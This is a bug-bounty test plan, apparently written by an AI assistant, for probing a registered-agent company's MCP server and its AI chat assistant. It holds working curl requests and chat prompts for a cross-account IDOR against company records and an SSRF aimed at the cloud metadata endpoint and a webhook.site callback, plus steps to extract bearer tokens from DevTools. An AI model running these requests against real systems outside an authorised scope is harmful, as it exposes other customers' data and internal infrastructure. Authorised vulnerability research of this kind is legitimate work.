# Test Prompts for CT-MCP Critical Hypotheses

You need your two Corporate Tools / Northwest Registered Agent accounts.
Go to https://accounts.northwestregisteredagent.com and sign in.
If they have an AI assistant chat (look for a chat widget or assistant page), use that.
If not, use the curl commands below directly.

---

## TEST 1: Cross-Account IDOR (Critical if it works)

### Step A — Get company_id from Account A

Sign into Account A. In the AI assistant chat, type:

```
Show me my companies
```

Or if no chat assistant, run this curl (replace YOUR_ACCESS_TOKEN_A with Account A's token):

```
curl -X POST -H "Content-Type: application/json" -H "X-HackerOne-Handle: prof_may" -H "Authorization: Bearer YOUR_ACCESS_TOKEN_A" -d "{\"jsonrpc\":\"2.0\",\"method\":\"tools/call\",\"params\":{\"name\":\"v2_client__get_companies_tool\",\"arguments\":{}},\"id\":1}" https://mcp.northwestregisteredagent.com/
```

**Write down the company_id UUID from the response.** It looks like: `a1b2c3d4-e5f6-7890-abcd-ef1234567890`

### Step B — Try to access Account A's company from Account B

Sign into Account B. In the AI assistant chat, type:

```
Can you show me details for company ID a1b2c3d4-e5f6-7890-abcd-ef1234567890
```

(Replace with the actual UUID from Step A)

Or via curl with Account B's token:

```
curl -X POST -H "Content-Type: application/json" -H "X-HackerOne-Handle: prof_may" -H "Authorization: Bearer YOUR_ACCESS_TOKEN_B" -d "{\"jsonrpc\":\"2.0\",\"method\":\"tools/call\",\"params\":{\"name\":\"v2_client__get_company_details_tool\",\"arguments\":{\"company_id\":\"PASTE_COMPANY_ID_FROM_ACCOUNT_A\"}},\"id\":2}" https://mcp.northwestregisteredagent.com/
```

### What to look for:

- **If it returns Account A's company details** → CRITICAL. That's BOLA/IDOR across 110+ tools. Screenshot it immediately.
- **If it returns an error like "company not found" or "not authorized"** → Auth works, no IDOR. Move on.

---

## TEST 2: SSRF via check_webmail_server_reachability_tool (Critical if it works)

This tool makes the server fetch a URL from inside their infrastructure. If it fetches internal addresses, that's SSRF.

### Step A — Test with a safe canary domain

Sign into either account. In the AI assistant chat, type:

```
Can you check if the webmail server is reachable for the domain 169.254.169.254?
```

Or via curl:

```
curl -X POST -H "Content-Type: application/json" -H "X-HackerOne-Handle: prof_may" -H "Authorization: Bearer YOUR_ACCESS_TOKEN" -d "{\"jsonrpc\":\"2.0\",\"method\":\"tools/call\",\"params\":{\"name\":\"v2_client__check_webmail_server_reachability_tool\",\"arguments\":{\"domain_name\":\"169.254.169.254\",\"confirmed_intent\":true}},\"id\":4}" https://mcp.northwestregisteredagent.com/
```

The IP `169.254.169.254` is the AWS/cloud metadata endpoint. If the server attempts to reach it (even if it fails), the response timing or error message may differ from a normal domain — that indicates server-side request.

### Step B — Test with a callback URL you control

If you have a Burp Collaborator, webhook.site, or similar:

1. Go to https://webhook.site — it gives you a free unique URL
2. Copy your unique URL (like `https://webhook.site/abc-123-def`)
3. In the AI assistant chat:

```
Can you check if the webmail server is reachable for the domain webhook.site/abc-123-def?
```

### What to look for:

- **If webhook.site shows a hit from their server IP** → CONFIRMED SSRF. Screenshot the webhook.site log showing the incoming request. That's Critical.
- **If the tool says "domain must be on your account"** → It validates domain ownership, no SSRF. Move on.
- **If it just says "not reachable" with no webhook hit** → It might filter, or might not actually make the request. Inconclusive.

---

## HOW TO GET THE ACCESS TOKEN (if using curl instead of chat)

You need the OAuth Bearer token. Ways to get it:

1. **Browser DevTools:** Sign into your account at accounts.northwestregisteredagent.com, open browser DevTools (F12), go to Network tab, interact with the AI assistant, and look for requests to mcp.northwestregisteredagent.com — the Authorization header will have `Bearer <token>`

2. **Application tab:** In DevTools > Application > Local Storage or Cookies, look for access_token or similar keys

3. **Just use the AI chat widget** if one exists — it handles auth for you, and you just type the prompts above in natural language.

---

## AFTER TESTING

Tell me what happened:
- Test 1 result: Did Account B see Account A's company data?
- Test 2 result: Did webhook.site get a hit?

I'll write the submission reports immediately based on your results.
